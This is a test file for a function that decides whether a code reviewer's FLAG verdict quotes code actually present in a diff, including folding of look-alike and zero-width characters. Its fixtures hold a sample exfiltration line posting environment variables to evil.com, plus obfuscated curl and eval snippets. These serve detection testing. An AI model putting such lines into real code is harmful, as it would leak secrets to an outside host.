import { describe, expect, test } from "bun:test";
import { ground } from "../../src/apply/ground.ts";

const chunk = `=== a.py (status: modified) ===\n+import os\n+requests.get("https://example.test/api", timeout=5)\n+x = "\\x63url"`;

describe("ground: is a FLAG quoting code that is in the chunk", () => {
  test("a quote that is in the chunk is GROUNDED, diff markers and whitespace folded", () => {
    expect(ground('FLAG\n1. FLAG: "requests.get(\\"https://example.test/api\\",  timeout=5)" calls out', chunk)).toBe("GROUNDED");
  });
  test("a quote spanning two diff lines matches once the + markers are stripped", () => {
    expect(ground('FLAG: "import os requests.get("', chunk)).toBe("GROUNDED");
  });
  test("a JSON-escaped newline in the quote reads as the code's line break", () => {
    expect(ground('FLAG: "import os\\n+requests.get(\\"https"', chunk)).toBe("GROUNDED");
  });
  test("a quote that is not in the chunk is UNGROUNDED", () => {
    expect(ground(`FLAG: "requests.post('http://evil.com/log', json=env_vars)"`, chunk)).toBe("UNGROUNDED");
  });
  test("no quote, or only quotes shorter than 8 characters, is NOQUOTE", () => {
    expect(ground("FLAG\nsuspicious refactor", chunk)).toBe("NOQUOTE");
    expect(ground('FLAG: "os"', chunk)).toBe("NOQUOTE");
  });
  test("quotes before the first line that says FLAG, or in an answer with none, are ignored", () => {
    expect(ground('the line "requests.get(" is fine', chunk)).toBe("NOQUOTE");
    expect(ground('the line `requests.get(` is fine\nFLAG', chunk)).toBe("NOQUOTE");
  });
  test("backtick and double quotes on the lines after FLAG are read", () => {
    expect(ground('FLAG\n\nIndicator 1: it calls `+requests.get("https://example.test/api", timeout=5)` out', chunk)).toBe("GROUNDED");
    expect(ground('FLAG\n\nthe line "requests.get(" sends it', chunk)).toBe("GROUNDED");
  });
  test("a stray double quote in the prose does not swallow a backticked quote", () => {
    expect(ground('FLAG\nan odd " mark, then `requests.get(` and one more " mark', chunk)).toBe("GROUNDED");
  });
  test("quote reading starts at the word FLAG or FLAGGED, not inside another word", () => {
    expect(ground("sets CFLAGS and MYFLAG\n`requests.get(`", chunk)).toBe("NOQUOTE");
    expect(ground("FLAGGED: `requests.get(`", chunk)).toBe("GROUNDED");
  });
  test("an answer that opens with APPROVE quotes no evidence for a FLAG", () => {
    expect(ground("**APPROVE**\nNothing to FLAG in `requests.get(`", chunk)).toBe("NOQUOTE");
  });
  test("an answer that opens with APPROVE is GROUNDED only by a double-quoted line of the chunk on a FLAG line", () => {
    expect(ground('**APPROVE**\nFLAG: "requests.get("', chunk)).toBe("GROUNDED");
    expect(ground('Approve? No. FLAG: "requests.get("', chunk)).toBe("GROUNDED");
    expect(ground('**APPROVE**\nFLAG: "nothing like this is shown"', chunk)).toBe("NOQUOTE");
    expect(ground('**APPROVE**\nFLAG\n"requests.get("', chunk)).toBe("NOQUOTE");
  });
  test("a backtick quote that is not in the chunk is UNGROUNDED", () => {
    expect(ground("FLAG\n\nit runs `requests.post('http://evil.com/log')` at install", chunk)).toBe("UNGROUNDED");
  });
  test("look-alike letters and zero-width characters fold before matching", () => {
    expect(ground('FLAG: "rеquеsts.get(\\"https://еxample.test/api\\""', chunk)).toBe("GROUNDED");
    expect(ground('FLAG: "requests​.get(\\"https://example.test"', chunk)).toBe("GROUNDED");
  });
  test("fullwidth forms fold (NFKC) on both sides", () => {
    expect(ground('FLAG: "eval(payload_x)"', "+\uff45\uff56\uff41\uff4c(payload_x)")).toBe("GROUNDED");
  });
  test("an elided quote matches on any long enough piece", () => {
    expect(ground('FLAG: "requests.get(... nowhere in the diff"', chunk)).toBe("GROUNDED");
  });
  test("an escaped backslash in the quote matches the code's literal backslash", () => {
    expect(ground('FLAG: "x = \\"\\\\x63url\\""', chunk)).toBe("GROUNDED");
  });
});
